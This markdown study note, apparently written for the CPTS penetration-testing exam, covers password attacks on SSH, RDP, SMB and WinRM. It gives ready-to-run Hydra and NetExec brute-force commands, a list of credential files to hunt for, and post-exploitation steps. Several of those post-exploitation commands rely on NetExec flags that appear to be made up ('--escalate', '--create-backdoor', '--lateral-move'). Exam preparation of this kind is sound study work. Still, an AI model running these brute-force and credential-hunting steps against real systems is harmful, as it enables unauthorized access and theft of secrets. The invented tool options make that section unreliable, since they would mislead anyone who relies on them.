```markdown
---
tags:
  - cpts
  - penetration-testing
  - network-services-password-attacks
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# Network Services Password Attacks

> **🎯 Objective:** Understand and perform password attacks on common network services.

---

## 📋 Overview

This section covers the techniques for conducting password attacks against various network services such as SSH, RDP, SMB, WinRM, FTP, HTTP Basic Auth, and others. It includes detailed command usage for tools like Hydra, NetExec, Medusa, and Evil-WinRM.

**Key Concepts:**
- **WinRM**: Windows Remote Management
- **SSH**: Secure Shell
- **RDP**: Remote Desktop Protocol
- **SMB**: Server Message Block
- **FTP**: File Transfer Protocol
- **HTTP Basic Auth**: HTTP Authentication Mechanism

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV -p- <target_ip>
```

### Service-Specific Enumeration
```bash
# SSH
nmap -p 22 <target_ip>

# RDP
nmap -p 3389 <target_ip>

# SMB
nmap -p 445 <target_ip>

# WinRM
nmap -p 5985,5986 <target_ip>
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak SSH passwords | Unauthorized access to server | High |
| Default RDP credentials | Remote control of desktop environment | Critical |
| SMB with weak passwords | Access to shared files and services | Medium |
| WinRM with default credentials | Control over Windows systems | High |
| FTP with plaintext authentication | Exposure of sensitive data | Low |

### Misconfiguration Checklist
- [ ] Weak SSH password policies
- [ ] Default RDP credentials in use
- [ ] SMB shares accessible without proper authentication
- [ ] WinRM enabled and using default credentials

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: SSH Brute Force
```bash
# Hydra attack
hydra -L user.list -P password.list ssh://<target_ip>

# NetExec attack
netexec ssh <target_ip> -u user.list -p password.list
```

### Attack Vector 2: RDP Brute Force
```bash
# Hydra attack
hydra -L user.list -P password.list rdp://<target_ip>

# NetExec attack
netexec rdp <target_ip> -u user.list -p password.list
```

### Attack Vector 3: SMB Brute Force
```bash
# Hydra attack
hydra -L user.list -P password.list smb://<target_ip>

# NetExec attack
netexec smb <target_ip> -u user.list -p password.list
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Elevate privileges on Windows systems
evil-winrm -i <target_ip> -u admin_user -p admin_password
netexec winrm <target_ip> -u user.list -p password.list --escalate
```

### Persistence & Lateral Movement
```bash
# Create a backdoor using SMB shares
netexec smb <target_ip> -u user -p password --create-backdoor

# Move laterally to other systems on the network
netexec smb <target_ip> -u user -p password --lateral-move
```

---

## 🗺️ Exam Mental Model

```text
Network Services -> SSH/RDP/SMB/WinRM -> Brute Force Tools (Hydra, NetExec) -> Exploit Successful Credentials -> Post-Exploitation Actions (Privilege Escalation, Persistence)
```

> [!SUCCESS] Network Services Rule of Thumb
> Always start with service-specific enumeration and brute force before moving to post-exploitation.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SSH Brute Force | Intrusion detection systems (IDS) monitoring failed login attempts | Strong password policies, account lockout after multiple failures |
| RDP Default Credentials | Network scanning tools detecting default credentials | Regularly update and change default passwords |
| SMB Weak Passwords | Security audits identifying weak authentication mechanisms | Implement strong encryption and multi-factor authentication |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use service-specific enumeration commands to identify open ports.
> 2. Employ Hydra, NetExec, and Medusa for brute force attacks on various services.
> 3. Post-exploitation involves privilege escalation and maintaining persistence.

---

## 🔗 Related Topics

- [[network-services]]
- [[password-cracking]]
- [[CPTS-PREP-OFFSec/attacking-enterprise-networks/post-exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: `Network Services`
- [ ] CTF Challenge: `Password Cracking`
- [ ] Reproduce exploit manually without tools
```